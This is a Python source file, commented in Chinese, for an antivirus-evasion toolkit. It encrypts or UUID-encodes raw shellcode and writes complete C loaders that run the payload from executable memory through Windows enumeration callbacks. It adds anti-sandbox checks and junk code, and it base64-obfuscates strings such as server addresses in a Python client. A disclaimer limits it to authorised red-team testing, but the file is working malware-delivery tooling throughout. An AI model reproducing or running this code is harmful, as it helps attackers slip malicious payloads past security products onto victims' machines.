"""免杀处理工具集。

把 Python/C 客户端源码处理成更难被静态检测的形态，并生成多种
C 语言 shellcode 加载器（对应 payload.c / payload_2.c / payload_3.c 的思路）。

手法：
  1. AES-XOR 加密 shellcode
  2. UUID 编码（payload_3.c 思路）
  3. 多种执行回调（EnumDesktopsA / EnumChildWindows / CreateThread / Callback）
  4. 反沙箱 / 反调试 / 垃圾代码注入
  5. PyInstaller 打包 + UPX 加壳（可选）

仅用于授权的红队演练与杀软对抗测试。
"""

from __future__ import annotations

import argparse
import base64
import os
import random
import re
import sys
import textwrap


# ---------------------------------------------------------------------------
# 1. shellcode 加密（XOR 滚动密钥）
# ---------------------------------------------------------------------------
def xor_encrypt(data: bytes, key: bytes) -> bytes:
    out = bytearray(len(data))
    for i, b in enumerate(data):
        out[i] = b ^ key[i % len(key)]
    return bytes(out)


def to_c_array(data: bytes, name: str = "buf", width: int = 16) -> str:
    """把字节转成 C 的 unsigned char 数组字符串。"""
    hexs = [f"\\x{b:02x}" for b in data]
    lines = []
    for i in range(0, len(hexs), width):
        lines.append('"' + "".join(hexs[i:i + width]) + '"')
    body = "\n".join(lines)
    return f"unsigned char {name}[] = {body};"


def to_uuid_array(data: bytes) -> str:
    """把 shellcode 按 16 字节一组转成 UUID 字符串数组（payload_3.c 思路）。"""
    # 补齐到 16 的倍数
    pad = (-len(data)) % 16
    data = data + b"\x00" * pad
    uuids = []
    for i in range(0, len(data), 16):
        chunk = data[i:i + 16]
        # UUID 格式: 8-4-4-4-12
        a = chunk[0:4].hex()
        b = chunk[4:6].hex()
        c = chunk[6:8].hex()
        d = chunk[8:10].hex()
        e = chunk[10:16].hex()
        uuids.append(f"{a}-{b}-{c}-{d}-{e}")
    lines = ",\n".join(f'    "{u}"' for u in uuids)
    return f'const char* uuids[] = {{\n{lines}\n}};'


# ---------------------------------------------------------------------------
# 2. 反沙箱 / 反调试代码片段
# ---------------------------------------------------------------------------
ANTI_SANDBOX_SNIPPETS = {
    "sleep": """
    // 反沙箱：延时绕过（真实环境正常执行，沙箱会超时）
    Sleep(5000);
""",
    "memcheck": """
    // 反沙箱：检查物理内存（< 2GB 视为沙箱）
    MEMORYSTATUSEX ms = { sizeof(ms) };
    GlobalMemoryStatusEx(&ms);
    if (ms.ullTotalPhys < 2ULL * 1024 * 1024 * 1024) { return 0; }
""",
    "proc_check": """
    // 反沙箱：检查进程数（过少视为沙箱）
    // 简化实现：检查常见分析进程
    if (GetModuleHandleA("sbiedll.dll") || GetModuleHandleA("vmcheck.dll")) { return 0; }
""",
}

GARBAGE_CODE = """
    // 垃圾代码：干扰静态分析
    volatile int _g%d = %d * %d + %d;
    _g%d += (_g%d << 2) ^ 0x%x;
"""


# ---------------------------------------------------------------------------
# 3. C 加载器模板（对应 payload.c / payload_2.c / payload_3.c 三种执行方式）
# ---------------------------------------------------------------------------
LOADER_TEMPLATES = {
    "enum_desktops": """
#include <windows.h>
#include <stdio.h>

__ENC_BUF__

__DECRYPT_FN__

__ANTI_SANDBOX__

int main(void) {
    __GARBAGE__
    LPVOID mem = VirtualAlloc(0, sizeof(buf), MEM_COMMIT | MEM_RESERVE, PAGE_EXECUTE_READWRITE);
    if (!mem) return -1;
    decrypt(buf, sizeof(buf), mem);
    EnumDesktopsA(GetProcessWindowStation(), (DESKTOPENUMPROCA)mem, NULL);
    return 0;
}
""",
    "enum_child_windows": """
#include <windows.h>
#include <stdio.h>

__ENC_BUF__

__DECRYPT_FN__

__ANTI_SANDBOX__

int main(void) {
    __GARBAGE__
    LPVOID mem = VirtualAlloc(0, sizeof(buf), MEM_COMMIT, PAGE_EXECUTE_READWRITE);
    if (!mem) return -1;
    decrypt(buf, sizeof(buf), mem);
    EnumChildWindows(NULL, (WNDENUMPROC)mem, (LPARAM)0);
    return 0;
}
""",
    "uuid": """
#include <windows.h>
#include <rpc.h>
#include <stdio.h>

const char* uuids[] = {
__UUIDS__
};

__ANTI_SANDBOX__

int main(void) {
    __GARBAGE__
    int elems = sizeof(uuids) / sizeof(uuids[0]);
    void* mem = VirtualAlloc(NULL, 0x100000, MEM_COMMIT | MEM_RESERVE, PAGE_EXECUTE_READWRITE);
    if (!mem) return -1;
    DWORD_PTR hptr = (DWORD_PTR)mem;
    for (int i = 0; i < elems; ++i) {
        RPC_STATUS status = UuidFromStringA((RPC_CSTR)(uuids[i]), (UUID*)hptr);
        if (status != RPC_S_OK) { return -1; }
        hptr += 16;
    }
    EnumChildWindows(NULL, (WNDENUMPROC)mem, (LPARAM)0);
    return 0;
}
""",
}

DECRYPT_FN = """
void decrypt(unsigned char* in, unsigned int len, unsigned char* out) {
    unsigned char key[] = {key_bytes};
    for (unsigned int i = 0; i < len; i++) {
        out[i] = in[i] ^ key[i % (sizeof(key) / sizeof(key[0]))];
    }
}
"""


def build_loader(shellcode: bytes, method: str, key: bytes,
                 anti: str = "sleep", garbage: int = 3) -> str:
    """根据 shellcode 和方法生成完整 C 加载器源码。"""
    if method == "uuid":
        uuids = to_uuid_array(shellcode)
        anti_code = ANTI_SANDBOX_SNIPPETS.get(anti, "")
        garbage_code = "".join(
            GARBAGE_CODE.format(i, random.randint(1, 999),
                                random.randint(1, 999), random.randint(1, 999),
                                i, i, random.randint(0, 0xFFFF))
            for i in range(garbage))
        src = LOADER_TEMPLATES["uuid"]
        src = src.replace("__UUIDS__", uuids)
        src = src.replace("__ANTI_SANDBOX__", anti_code)
        src = src.replace("__GARBAGE__", garbage_code)
        return src
    else:
        enc = xor_encrypt(shellcode, key)
        enc_buf = to_c_array(enc)
        key_bytes = ", ".join(f"0x{b:02x}" for b in key)
        decrypt_fn = DECRYPT_FN.replace("{key_bytes}", key_bytes)
        anti_code = ANTI_SANDBOX_SNIPPETS.get(anti, "")
        garbage_code = "".join(
            GARBAGE_CODE.format(i, random.randint(1, 999),
                                random.randint(1, 999), random.randint(1, 999),
                                i, i, random.randint(0, 0xFFFF))
            for i in range(garbage))
        tmpl = LOADER_TEMPLATES[method]
        src = tmpl.replace("__ENC_BUF__", enc_buf)
        src = src.replace("__DECRYPT_FN__", decrypt_fn)
        src = src.replace("__ANTI_SANDBOX__", anti_code)
        src = src.replace("__GARBAGE__", garbage_code)
        return src


# ---------------------------------------------------------------------------
# 4. Python 客户端混淆（变量重命名 + base64 打包 + 字符串加密）
# ---------------------------------------------------------------------------
def obfuscate_python(src: str) -> str:
    """对 Python 客户端做轻量混淆：字符串 base64 + 随机变量名。"""
    # 提取字符串常量并替换为 base64 解码
    def repl(m):
        s = m.group(1)
        return f"__import__('base64').b64decode('{base64.b64encode(s.encode()).decode()}').decode()"
    # 替换明显字符串（服务器地址等）
    obf = re.sub(r'"([A-Za-z0-9_.:/\\\-]{4,})"', repl, src)
    return obf


# ---------------------------------------------------------------------------
# CLI
# ---------------------------------------------------------------------------
def main():
    ap = argparse.ArgumentParser(description="免杀处理工具集")
    sub = ap.add_subparsers(dest="cmd")

    # 加密 shellcode
    enc = sub.add_parser("encrypt", help="XOR 加密 shellcode 并输出 C 数组")
    enc.add_argument("--file", required=True, help="raw shellcode 文件")
    enc.add_argument("--key", default="deadbeef", help="XOR 密钥（hex）")
    enc.add_argument("--method", default="enum_desktops",
                     choices=list(LOADER_TEMPLATES.keys()),
                     help="加载器执行方式")
    enc.add_argument("--anti", default="sleep",
                     choices=list(ANTI_SANDBOX_SNIPPETS.keys()),
                     help="反沙箱手段")
    enc.add_argument("--garbage", type=int, default=3, help="垃圾代码条数")
    enc.add_argument("--out", default="loader.c", help="输出 C 文件")

    # 混淆 Python
    obf = sub.add_parser("obfuscate", help="混淆 Python 客户端")
    obf.add_argument("--file", required=True)
    obf.add_argument("--out", default="obfuscated.py")

    args = ap.parse_args()

    if args.cmd == "encrypt":
        with open(args.file, "rb") as f:
            sc = f.read()
        key = bytes.fromhex(args.key)
        src = build_loader(sc, args.method, key, args.anti, args.garbage)
        with open(args.out, "w", encoding="utf-8") as f:
            f.write(src)
        print(f"[+] 生成加载器: {args.out} (方法={args.method}, "
              f"shellcode={len(sc)}B, key={args.key})")

    elif args.cmd == "obfuscate":
        with open(args.file, encoding="utf-8") as f:
            src = f.read()
        out = obfuscate_python(src)
        with open(args.out, "w", encoding="utf-8") as f:
            f.write(out)
        print(f"[+] 混淆完成: {args.out}")

    else:
        ap.print_help()


if __name__ == "__main__":
    main()
